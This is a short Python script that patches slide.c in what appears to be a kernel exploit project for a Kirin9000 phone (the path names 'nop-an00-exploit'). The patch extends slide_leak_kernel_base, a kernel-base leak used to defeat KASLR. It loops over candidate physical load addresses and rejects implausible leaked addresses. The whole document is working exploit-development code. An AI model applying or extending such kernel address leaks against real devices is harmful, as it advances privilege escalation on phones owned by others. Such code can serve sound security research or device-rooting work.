import io

p = r'E:\Kirin9000-43499\work\nop-an00-exploit\src\slide.c'
s = open(p, encoding='utf-8').read()

s = s.replace('#define SLIDE_PSELECT_WORD_SHIFT 0',
              '#ifndef SLIDE_PSELECT_WORD_SHIFT\n#define SLIDE_PSELECT_WORD_SHIFT 0\n#endif')

old_range = """  uint64_t off = p0_alias_image_offset(SLIDE_NFULNL_LOGGER);
  uint64_t stext = leaked - off;"""
new_range = """  uint64_t off = p0_alias_image_offset(SLIDE_NFULNL_LOGGER);
  uint64_t stext = leaked - off;
  if (stext < 0xffffffc000000000ULL || stext > 0xffffffc100000000ULL ||
      (stext & 0xfffULL) != 0) {
    pr_warning("slide implausible stext=%016llx leaked=%016llx off=%016llx "
               "delta=%016llx\\n", (unsigned long long)stext,
               (unsigned long long)leaked, (unsigned long long)off,
               (unsigned long long)p0_kernel_phys_delta);
    return 0;
  }"""
assert old_range in s
s = s.replace(old_range, new_range)

old_head = """int slide_leak_kernel_base(void) {
  for (int attempt = 1; attempt <= SLIDE_MAX_ATTEMPTS; attempt++) {"""
new_head = """int slide_leak_kernel_base(void) {
  static const uintptr_t candidates[] = P0_KERNEL_PHYS_LOAD_CANDIDATES;
  for (size_t ci = 0; ci < sizeof(candidates) / sizeof(candidates[0]); ci++) {
  p0_kernel_phys_delta = candidates[ci] - P0_PHYS_OFFSET;
  pr_info("slide p0 delta candidate %zu = %016zx\\n", ci,
          (size_t)p0_kernel_phys_delta);
  for (int attempt = 1; attempt <= SLIDE_MAX_ATTEMPTS; attempt++) {"""
assert old_head in s
s = s.replace(old_head, new_head)

old_tail = """    return 1;
  }

  return 0;
}"""
new_tail = """    return 1;
  }
  }

  return 0;
}"""
assert old_tail in s
s = s.replace(old_tail, new_tail, 1)

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('slide.c patched')
